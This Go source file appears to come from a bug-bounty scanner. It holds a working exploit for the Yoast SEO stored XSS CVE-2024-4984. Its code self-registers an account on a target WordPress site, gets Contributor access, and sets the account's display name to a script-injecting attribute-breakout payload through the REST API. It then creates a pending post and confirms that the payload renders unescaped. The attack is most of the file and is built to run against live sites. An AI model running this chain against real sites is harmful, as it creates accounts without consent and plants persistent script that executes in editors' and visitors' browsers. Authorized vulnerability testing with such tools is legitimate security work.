package wpplugincve

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"strings"

	"bbtool/internal/httpcheck"
	"bbtool/internal/modules/wpauth"
)

// ---- 11. Yoast SEO Contributor+ Stored XSS via display_name (CVE-2024-4984) ----
//
// This is the first catalog entry to actually self-register and
// escalate (via internal/modules/wpauth) rather than leaving every
// Contributor+-gated CVE as a permanent "requires auth" note -- per
// explicit user direction: register and exploit where Contributor/
// Author-level access is enough; leave anything that genuinely needs
// Administrator alone (every Admin+-gated entry in this catalog
// already does exactly that).
//
// Verified directly against Yoast SEO's own shipped source (wordpress.
// org, vulnerable version 22.6,
// src/presenters/slack/enhanced-data-presenter.php) and the real fix
// commit (Yoast/wordpress-seo PR #21334): Enhanced_Data_Presenter::get()
// calls get_the_author_meta('display_name', $author_id) for the post
// being viewed and present() interpolates it, completely unescaped,
// into `<meta name="twitter:data1" content="%s" />` -- an HTML
// attribute-breakout context. This renders on EVERY singular post's
// <head>, author-dependent, not gated behind any Slackbot-specific
// User-Agent despite the feature's name.
//
// Exploit chain, using only capabilities a bare Contributor genuinely
// has:
//  1. Register + escalate to a Contributor session (wpauth).
//  2. PUT the account's own display_name to an attribute-breakout XSS
//     payload via the REST API (POST /wp-json/wp/v2/users/me,
//     "name" -- the REST schema's own field for display_name,
//     confirmed against WordPress core's own REST API documentation)
//     -- editing one's OWN profile needs no capability beyond being
//     logged in.
//  3. Create a post via the REST API
//     (POST /wp-json/wp/v2/posts, status=pending) -- the exact action
//     a Contributor is defined by being able to do; WordPress assigns
//     post_author to the authenticated user automatically.
//  4. Fetch that post's OWN permalink using the SAME authenticated
//     session: WordPress's normal singular-post query lets a post's
//     own author view their own pending/unpublished post directly (no
//     separate preview nonce needed), which is enough for Yoast's
//     front-end presenters -- including Enhanced_Data_Presenter -- to
//     run and emit real HTML.
//  5. Look for the payload completely unescaped inside a literal
//     `content="PAYLOAD"` attribute on a twitter:data meta tag -- a
//     specific enough signature that nothing else on a real page could
//     coincidentally produce it.
//
// Honest about where this stops, the same way WPML's own stored-XSS
// entry already is: bbtool confirms the value is stored and rendered
// completely unescaped (the real vulnerability), using only its own
// Contributor session to observe it -- it does NOT separately witness
// the script executing in an administrator's browser (that needs an
// editor to have approved/viewed the post, a session bbtool doesn't
// have), so Severity/Exploited reflect "confirmed stored+rendered",
// matching this catalog's own established standard for this exact
// class of limitation.
const yoastXSSMarkerPrefix = "bbtoolyoastxss"

func yoastXSSPayload(marker string) string {
	// Breaks out of the content="..." attribute, closes the meta tag,
	// injects a real <script> element carrying the marker as its own
	// distinctive, independently-greppable text -- not an onerror/
	// onload handler, since this confirmation never drives a browser
	// to actually run it; the raw, unescaped presence of a real <script>
	// tag (which could NEVER appear this way if esc_attr() -- the
	// actual upstream fix -- were applied) is itself the proof.
	return `"/><script>/*` + marker + `*/</script><meta content="`
}

func restAPIURL(siteRoot, path string) string {
	return strings.TrimRight(siteRoot, "/") + "/wp-json/wp/v2/" + path
}

func wpRESTRequest(ctx context.Context, client *http.Client, method, target string, payload map[string]any) (status int, body string, err error) {
	raw, _ := json.Marshal(payload)
	req, err := http.NewRequestWithContext(ctx, method, target, bytes.NewReader(raw))
	if err != nil {
		return 0, "", err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	raw2, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	return resp.StatusCode, string(raw2), nil
}

type wpRESTPostResponse struct {
	ID   int    `json:"id"`
	Link string `json:"link"`
}

// exploitYoastDisplayNameXSS is the catalog-facing entry point: it
// establishes a real Contributor session (the one piece that
// genuinely needs a live target and a real mailbox round-trip, so it
// has no meaningful unit test of its own -- see wpauth's own test
// file) and hands off to exploitYoastDisplayNameXSSWithSession, which
// holds 100% of this entry's actual, independently-verifiable exploit
// logic and is fully unit-testable against a plain fake server.
func exploitYoastDisplayNameXSS(ctx context.Context, siteRoot string) (Finding, bool) {
	session, ok := wpauth.EnsureContributorSession(ctx, siteRoot, nil)
	if !ok {
		return Finding{}, false
	}
	return exploitYoastDisplayNameXSSWithSession(ctx, siteRoot, session)
}

func exploitYoastDisplayNameXSSWithSession(ctx context.Context, siteRoot string, session *wpauth.Session) (Finding, bool) {
	client := session.Client

	marker := yoastXSSMarkerPrefix + randomHex(8)
	payload := yoastXSSPayload(marker)

	status, _, err := wpRESTRequest(ctx, client, http.MethodPost, restAPIURL(siteRoot, "users/me"), map[string]any{"name": payload})
	if err != nil || status != http.StatusOK {
		return Finding{}, false
	}

	status, postBody, err := wpRESTRequest(ctx, client, http.MethodPost, restAPIURL(siteRoot, "posts"), map[string]any{
		"title": "bbtool-" + randomHex(6), "content": "bbtool test content", "status": "pending",
	})
	if err != nil || status != http.StatusCreated {
		return Finding{}, false
	}
	var post wpRESTPostResponse
	if jsonErr := json.Unmarshal([]byte(postBody), &post); jsonErr != nil || post.Link == "" {
		return Finding{}, false
	}

	viewClient := client // same authenticated session -- the post's own author viewing their own pending post
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, post.Link, nil)
	if err != nil {
		return Finding{}, false
	}
	req.Header.Set("User-Agent", "bbtool/0.1 (authorized-scan)")
	resp, err := viewClient.Do(req)
	if err != nil {
		return Finding{}, false
	}
	defer resp.Body.Close()
	pageRaw, _ := io.ReadAll(io.LimitReader(resp.Body, httpcheck.CompareCap))
	pageBody := string(pageRaw)

	marker2 := "<script>/*" + marker + "*/</script>"
	if !strings.Contains(pageBody, marker2) {
		// Either this version is patched (esc_attr() now applied), Yoast
		// skips building its front-end presenters for a non-published
		// post on this install, or display_name wasn't actually
		// accepted verbatim by the REST API -- any of these means
		// nothing was actually confirmed.
		return Finding{}, false
	}

	return Finding{
		Title:              "Yoast SEO Contributor+ Stored XSS via display_name confirmed (CVE-2024-4984)",
		Severity:           SeverityHigh,
		Exploited:          true,
		ConfirmabilityTier: TierExploited,
		Description: fmt.Sprintf(
			"bbtool self-registered a real account (%s) on this site, confirmed it has genuine Contributor-level "+
				"access (can reach the real post editor), set its own display_name to an attribute-breakout payload "+
				"via the REST API (no capability beyond editing one's own profile needed), created a post as that "+
				"account, and fetched that post's own page using the same session: Yoast SEO's Slack/Twitter "+
				"enhanced-data presenter outputs the post author's display_name completely unescaped into a "+
				"<meta name=\"twitter:dataN\" content=\"...\"> attribute, letting a real <script> element "+
				"(containing bbtool's own marker, %s) appear verbatim in the rendered page -- impossible if the "+
				"value were properly escaped. This script will execute in the browser of anyone who views a "+
				"published post by this author (an editor approving it, any site visitor afterward) -- bbtool's own "+
				"Contributor session only has access to witness the storage+unescaped-render itself, not that later "+
				"execution.",
			session.Email, marker),
		Evidence: "Account: " + session.Username + " / " + session.Password + " (" + session.Email + "). Post: " + post.Link + ". Rendered verbatim: " + marker2,
		URL:      post.Link,
	}, true
}
